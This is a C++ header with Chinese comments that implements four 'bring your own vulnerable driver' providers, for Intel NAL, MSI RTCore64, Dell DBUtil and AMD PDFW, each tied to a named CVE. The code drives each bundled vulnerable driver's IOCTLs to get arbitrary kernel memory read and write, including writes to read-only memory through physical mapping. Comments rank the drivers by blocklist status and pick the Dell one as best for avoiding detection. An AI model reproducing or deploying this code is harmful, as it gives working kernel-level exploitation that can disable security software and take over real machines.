// Providers.h - 三个 BYOVD 漏洞驱动 provider（Intel/RTCore64/Dell）+ 回退链
#pragma once

#include "../common.h"
#include "KernelRw.h"

namespace receipt {

// ============ 通用：从 exe 目录/resources 读驱动文件 ============
inline std::vector<uint8_t> ReadEmbeddedDriver(const std::wstring& fileName) {
    // 候选目录：exe 目录 + exe 目录/resources
    wchar_t exeBuf[MAX_PATH] = {0};
    GetModuleFileNameW(nullptr, exeBuf, MAX_PATH);
    std::wstring exePath(exeBuf);
    size_t pos = exePath.find_last_of(L"\\/");
    std::wstring exeDir = exePath.substr(0, pos);

    std::vector<std::wstring> candidates = {
        exeDir + L"\\" + fileName,
        exeDir + L"\\resources\\" + fileName,
    };

    for (auto& p : candidates) {
        HANDLE h = CreateFileW(p.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h == INVALID_HANDLE_VALUE) continue;
        DWORD size = GetFileSize(h, nullptr);
        std::vector<uint8_t> data(size);
        DWORD read = 0;
        ReadFile(h, data.data(), size, &read, nullptr);
        CloseHandle(h);
        if (!data.empty()) return data;
    }
    return {};
}

// ============ Provider 0：Intel NAL (iqvw64e.sys) ============
struct IntelNalProvider : KernelRwProviderBase {
    const wchar_t* name() const override { return L"Intel NAL (iqvw64e.sys)"; }
    const wchar_t* devicePaths() const override { return L"\\\\.\\Nal\0"; }
    const wchar_t* blacklistLevel() const override { return L"Cert（按证书封禁）"; }
    const wchar_t* description() const override { return L"CVE-2015-2291 · MemCopy 直接虚拟读写 · 内嵌"; }

    bool getDriverBytes(std::vector<uint8_t>& bytes, std::wstring& err) override {
        bytes = ReadEmbeddedDriver(L"IntelDriver.sys");
        if (bytes.empty()) { err = L"未找到 IntelDriver.sys"; return false; }
        err.clear();
        return true;
    }

    // 命令结构
    struct COPY_MEMORY_BUFFER_INFO { uint64_t case_number, reserved, source, destination, length; };
    struct GET_PHYS_ADDRESS_BUFFER_INFO { uint64_t case_number, reserved, return_physical_address, address_to_translate; };
    struct MAP_IO_SPACE_BUFFER_INFO { uint64_t case_number, reserved, return_value, return_virtual_address, physical_address_to_map; uint32_t size; };
    struct UNMAP_IO_SPACE_BUFFER_INFO { uint64_t case_number, reserved1, reserved2, virt_address, reserved3; uint32_t number_of_bytes; };

    static constexpr uint32_t IOCTL_MANAGE = 0x80862007;

    bool MemCopy(uint64_t dest, uint64_t src, uint64_t size) {
        COPY_MEMORY_BUFFER_INFO req{};
        req.case_number = 0x33; req.source = src; req.destination = dest; req.length = size;
        DWORD ret = 0;
        return DeviceIoControl(device_, IOCTL_MANAGE, &req, sizeof(req), nullptr, 0, &ret, nullptr) != FALSE;
    }

    bool readMemory(uint64_t addr, void* buffer, uint64_t size) override {
        return MemCopy(reinterpret_cast<uint64_t>(buffer), addr, size);
    }
    bool writeMemory(uint64_t addr, const void* buffer, uint64_t size) override {
        return MemCopy(addr, reinterpret_cast<uint64_t>(buffer), size);
    }

    bool writeToReadOnlyMemory(uint64_t addr, const void* buffer, uint32_t size) override {
        GET_PHYS_ADDRESS_BUFFER_INFO gp{};
        gp.case_number = 0x25; gp.address_to_translate = addr;
        DWORD ret = 0;
        if (!DeviceIoControl(device_, IOCTL_MANAGE, &gp, sizeof(gp), nullptr, 0, &ret, nullptr) || gp.return_physical_address == 0)
            return false;

        MAP_IO_SPACE_BUFFER_INFO mp{};
        mp.case_number = 0x19; mp.physical_address_to_map = gp.return_physical_address; mp.size = size;
        if (!DeviceIoControl(device_, IOCTL_MANAGE, &mp, sizeof(mp), nullptr, 0, &ret, nullptr) || mp.return_virtual_address == 0)
            return false;

        bool ok = writeMemory(mp.return_virtual_address, buffer, size);

        UNMAP_IO_SPACE_BUFFER_INFO um{};
        um.case_number = 0x1A; um.virt_address = mp.return_virtual_address; um.number_of_bytes = size;
        DeviceIoControl(device_, IOCTL_MANAGE, &um, sizeof(um), nullptr, 0, &ret, nullptr);
        return ok;
    }
};

// ============ Provider 1：RTCore64 (MSI Afterburner) ============
struct RTCore64Provider : KernelRwProviderBase {
    const wchar_t* name() const override { return L"RTCore64 (MSI Afterburner)"; }
    const wchar_t* devicePaths() const override { return L"\\\\.\\RTCore64\0"; }
    const wchar_t* blacklistLevel() const override { return L"Page hash"; }
    const wchar_t* description() const override { return L"CVE-2019-16098 · ReadVM/WriteVM 直接虚拟读写 · 内嵌"; }

    static constexpr uint32_t IOCTL_READVM = 0x80002048;
    static constexpr uint32_t IOCTL_WRITEVM = 0x8000204C;

    bool getDriverBytes(std::vector<uint8_t>& bytes, std::wstring& err) override {
        bytes = ReadEmbeddedDriver(L"RTCore64.sys");
        if (bytes.empty()) { err = L"未找到 RTCore64.sys"; return false; }
        err.clear();
        return true;
    }

    struct RTCORE_REQUEST {
        uint64_t Unknown0;
        uint64_t Address;
        uint64_t Unknown1;
        uint32_t Size;
        uint32_t Value;
        uint64_t Unknown2;
        uint64_t Unknown3;
    };
    static constexpr uint32_t RTCORE_REQ_SIZE = 48;

    bool ReadPrimitive(uint64_t address, uint32_t& value) {
        value = 0;
        RTCORE_REQUEST req{};
        req.Address = address; req.Size = 4;
        DWORD ret = 0;
        if (!DeviceIoControl(device_, IOCTL_READVM, &req, RTCORE_REQ_SIZE, &req, RTCORE_REQ_SIZE, &ret, nullptr))
            return false;
        value = req.Value;
        return true;
    }

    bool WritePrimitive(uint64_t address, uint32_t value) {
        RTCORE_REQUEST req{};
        req.Address = address; req.Size = 4; req.Value = value;
        DWORD ret = 0;
        return DeviceIoControl(device_, IOCTL_WRITEVM, &req, RTCORE_REQ_SIZE, &req, RTCORE_REQ_SIZE, &ret, nullptr) != FALSE;
    }

    bool readMemory(uint64_t addr, void* buffer, uint64_t size) override {
        if (size == 0) return true;
        uint64_t start = addr & ~3ULL;
        uint64_t end = (addr + size + 3) & ~3ULL;
        std::vector<uint8_t> tmp(end - start);
        for (uint64_t off = 0; off < tmp.size(); off += 4) {
            uint32_t v = 0;
            if (!ReadPrimitive(start + off, v)) return false;
            memcpy(tmp.data() + off, &v, 4);
        }
        memcpy(buffer, tmp.data() + (addr - start), size);
        return true;
    }

    bool writeMemory(uint64_t addr, const void* buffer, uint64_t size) override {
        if (size == 0) return true;
        uint64_t start = addr & ~3ULL;
        uint64_t end = (addr + size + 3) & ~3ULL;
        std::vector<uint8_t> tmp(end - start);
        for (uint64_t off = 0; off < tmp.size(); off += 4) {
            uint32_t v = 0;
            if (!ReadPrimitive(start + off, v)) return false;
            memcpy(tmp.data() + off, &v, 4);
        }
        memcpy(tmp.data() + (addr - start), buffer, size);
        for (uint64_t off = 0; off < tmp.size(); off += 4) {
            uint32_t v = *reinterpret_cast<uint32_t*>(tmp.data() + off);
            if (!WritePrimitive(start + off, v)) return false;
        }
        return true;
    }

    bool writeToReadOnlyMemory(uint64_t addr, const void* buffer, uint32_t size) override {
        return writeMemory(addr, buffer, size);
    }
};

// ============ Provider 2：Dell DBUtilDrv2 ============
struct DellDBUtilProvider : KernelRwProviderBase {
    const wchar_t* name() const override { return L"Dell DBUtilDrv2 (dbutildrv2.sys)"; }
    // 逆向确认（2026-12-06）：DellDBUtil.sys 内 utf16le 字符串为
    //   \Device\DBUtil_2_5 与 \DosDevices\DBUtil_2_5，真实设备名是 DBUtil_2_5。
    // 旧代码写 DBUtilDrv2 / DBUtil_2_3 均不存在 → 永远打不开设备，Dell 链失效。
    const wchar_t* devicePaths() const override { return L"\\\\.\\DBUtil_2_5\0\\\\.\\DBUtil_2_3\0\\\\.\\DBUtilDrv2\0"; }
    const wchar_t* blacklistLevel() const override { return L"无（抗检测优选）"; }
    const wchar_t* description() const override { return L"CVE-2021-36276 / CVE-2021-21551 · ReadVM/WriteVM 直接虚拟读写 · 内嵌"; }

    static constexpr uint32_t IOCTL_READVM = 0x9B0C1EC4;
    static constexpr uint32_t IOCTL_WRITEVM = 0x9B0C1EC8;
    static constexpr int HEADER_SIZE = 24;

    bool getDriverBytes(std::vector<uint8_t>& bytes, std::wstring& err) override {
        bytes = ReadEmbeddedDriver(L"DellDBUtil.sys");
        if (bytes.empty()) { err = L"未找到 DellDBUtil.sys"; return false; }
        err.clear();
        return true;
    }

    bool readMemory(uint64_t addr, void* buffer, uint64_t size) override {
        if (size == 0) return true;
        size_t total = HEADER_SIZE + size;
        std::vector<uint8_t> p(total, 0);
        uint64_t unused = 0xDEADBEEF;
        memcpy(p.data(), &unused, 8);
        memcpy(p.data() + 8, &addr, 8);
        uint64_t zero = 0;
        memcpy(p.data() + 16, &zero, 8);
        DWORD ret = 0;
        if (!DeviceIoControl(device_, IOCTL_READVM, p.data(), (DWORD)total, p.data(), (DWORD)total, &ret, nullptr))
            return false;
        memcpy(buffer, p.data() + HEADER_SIZE, size);
        return true;
    }

    bool writeMemory(uint64_t addr, const void* buffer, uint64_t size) override {
        if (size == 0) return true;
        size_t total = HEADER_SIZE + size;
        std::vector<uint8_t> p(total, 0);
        uint64_t unused = 0xDEADBEEF;
        memcpy(p.data(), &unused, 8);
        memcpy(p.data() + 8, &addr, 8);
        uint64_t zero = 0;
        memcpy(p.data() + 16, &zero, 8);
        memcpy(p.data() + HEADER_SIZE, buffer, size);
        DWORD ret = 0;
        return DeviceIoControl(device_, IOCTL_WRITEVM, p.data(), (DWORD)total, p.data(), (DWORD)total, &ret, nullptr) != FALSE;
    }

    bool writeToReadOnlyMemory(uint64_t addr, const void* buffer, uint32_t size) override {
        return writeMemory(addr, buffer, size);
    }
};

// ============ Provider 3：AMD PDFW (PdFwKrnl.sys / pdFwX64.sys) ============
// 参考 KDU amd.cpp 的 PdFwReadVirtualMemory / PdFwWriteVirtualMemory。
// CVE-2023-20598：驱动未校验 dest/src 指针直接 memcpy，实现任意虚拟地址读写。
// 与 Dell DBUtil / Intel NAL 语义同构（直接虚拟地址读写，无需 page walk）。
struct AmdPdfwProvider : KernelRwProviderBase {
    const wchar_t* name() const override { return L"AMD PDFW (PdFwKrnl.sys)"; }
    // KDU 确认 DriverName=DeviceName=PdFwKrnl，符号链接 \\.\PdFwKrnl
    const wchar_t* devicePaths() const override { return L"\\\\.\\PdFwKrnl\0"; }
    const wchar_t* blacklistLevel() const override { return L"CVE-2023-20598"; }
    const wchar_t* description() const override { return L"CVE-2023-20598 · MemCopy 任意虚拟地址读写 · 仅 AMD 平台 · 内嵌"; }

    // IOCTL_AMDPDFW_MEMCPY
    static constexpr uint32_t IOCTL_MEMCPY = 0x80002014;

    // 与 KDU amd.h 的 PDFW_MEMCPY 布局一致（自然对齐，sizeof=48）
    struct PDFW_MEMCPY {
        uint8_t  Reserved[16];
        uint64_t Destination;
        uint64_t Source;
        uint64_t Reserved2;
        uint32_t Size;
        uint32_t Reserved3;
    };

    bool getDriverBytes(std::vector<uint8_t>& bytes, std::wstring& err) override {
        bytes = ReadEmbeddedDriver(L"PdFwKrnl.sys");
        if (bytes.empty()) { err = L"未找到 PdFwKrnl.sys（AMD PDFW 驱动）"; return false; }
        err.clear();
        return true;
    }

    bool MemCopy(uint64_t dest, uint64_t src, uint64_t size) {
        PDFW_MEMCPY req{};
        req.Destination = dest;
        req.Source = src;
        req.Size = static_cast<uint32_t>(size);
        DWORD ret = 0;
        return DeviceIoControl(device_, IOCTL_MEMCPY, &req, sizeof(req), &req, sizeof(req), &ret, nullptr) != FALSE;
    }

    bool readMemory(uint64_t addr, void* buffer, uint64_t size) override {
        return MemCopy(reinterpret_cast<uint64_t>(buffer), addr, size);
    }
    bool writeMemory(uint64_t addr, const void* buffer, uint64_t size) override {
        return MemCopy(addr, reinterpret_cast<uint64_t>(buffer), size);
    }
    bool writeToReadOnlyMemory(uint64_t addr, const void* buffer, uint32_t size) override {
        return writeMemory(addr, buffer, size);
    }
};

} // namespace receipt
